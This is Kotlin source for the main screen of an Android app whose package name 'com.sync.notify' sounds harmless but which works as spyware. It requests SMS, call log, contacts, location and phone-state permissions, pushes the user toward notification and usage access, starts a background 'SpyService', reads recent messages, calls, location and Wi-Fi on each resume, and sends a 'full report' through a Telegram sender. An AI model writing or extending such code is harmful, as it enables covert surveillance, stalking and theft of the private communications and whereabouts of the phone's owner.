package com.sync.notify

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.recyclerview.widget.LinearLayoutManager
import androidx.recyclerview.widget.RecyclerView

class MainActivity: AppCompatActivity() {

 private lateinit var recycler: RecyclerView
 private lateinit var status: TextView
 private lateinit var btnTelegram: Button

 override fun onCreate(savedInstanceState: Bundle?) {
 super.onCreate(savedInstanceState)
 setContentView(R.layout.activity_main)

 recycler = findViewById(R.id.recycler)
 status = findViewById(R.id.txtStatus)
 btnTelegram = findViewById(R.id.btnTelegram)
 recycler.layoutManager = LinearLayoutManager(this)

 findViewById<Button>(R.id.btnPermission).setOnClickListener {
 requestAllPermissions()
 openNotificationAccess()
 }

 findViewById<Button>(R.id.btnUsage).setOnClickListener {
 openUsageAccess()
 }

 findViewById<Button>(R.id.btnReport).setOnClickListener {
 TelegramSender.sendFullReport(this)
 Toast.makeText(this, "Rapor gönderiliyor...", Toast.LENGTH_SHORT).show()
 }

 btnTelegram.setOnClickListener {
 val yeni = !TelegramSender.isEnabled(this)
 TelegramSender.setEnabled(this, yeni)
 updateTelegramButton()
 Toast.makeText(
 this,
 if (yeni) "Telegram açıldı" else "Telegram kapatıldı",
 Toast.LENGTH_SHORT
 ).show()
 }

 findViewById<Button>(R.id.btnClear).setOnClickListener {
 DataStore.clear(this)
 refresh()
 }

 requestAllPermissions()
 startSpyService()
 updateTelegramButton()
 }

 override fun onResume() {
 super.onResume()
 SmsReader.readRecent(this, 30)
 CallReader.readRecent(this, 30)
 LocationTracker.capture(this)
 WifiReader.capture(this)
 refresh()
 }

 private fun startSpyService() {
 try {
 val svc = Intent(this, SpyService::class.java)
 if (Build.VERSION.SDK_INT >= 26) {
 startForegroundService(svc)
 } else {
 startService(svc)
 }
 } catch (e: Exception) {
 }
 }

 private fun updateTelegramButton() {
 btnTelegram.text = if (TelegramSender.isEnabled(this)) "Telegram: AÇIK" else "Telegram: KAPALI"
 }

 private fun requestAllPermissions() {
 val perms = mutableListOf<String>()
 perms.add(Manifest.permission.ACCESS_FINE_LOCATION)
 perms.add(Manifest.permission.ACCESS_COARSE_LOCATION)
 perms.add(Manifest.permission.READ_SMS)
 perms.add(Manifest.permission.READ_CALL_LOG)
 perms.add(Manifest.permission.READ_CONTACTS)
 perms.add(Manifest.permission.READ_PHONE_STATE)
 if (Build.VERSION.SDK_INT >= 33) {
 perms.add(Manifest.permission.POST_NOTIFICATIONS)
 perms.add(Manifest.permission.NEARBY_WIFI_DEVICES)
 }
 val missing = perms.filter {
 ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
 }
 if (missing.isNotEmpty()) {
 ActivityCompat.requestPermissions(this, missing.toTypedArray(), 100)
 }
 }

 private fun openNotificationAccess() {
 try {
 startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
 } catch (e: Exception) {
 Toast.makeText(this, "Bildirim erişimi ayarını elle aç", Toast.LENGTH_LONG).show()
 }
 }

 private fun openUsageAccess() {
 try {
 startActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS))
 } catch (e: Exception) {
 Toast.makeText(this, "Kullanım erişimi ayarını elle aç", Toast.LENGTH_LONG).show()
 }
 }

 private fun refresh() {
 val enabled = isNotificationAccessEnabled()
 val list = DataStore.getAll(this)
 status.text = if (enabled)
 "Durum: Bildirim erişimi AÇIK | Kayıt: ${list.size}"
 else
 "Durum: Bildirim erişimi KAPALI - 'İzinler' butonuna bas | Kayıt: ${list.size}"
 recycler.adapter = LogAdapter(list)
 }

 private fun isNotificationAccessEnabled(): Boolean {
 val flat = Settings.Secure.getString(contentResolver, "enabled_notification_listeners") ?: return false
 return flat.contains(packageName)
 }
}
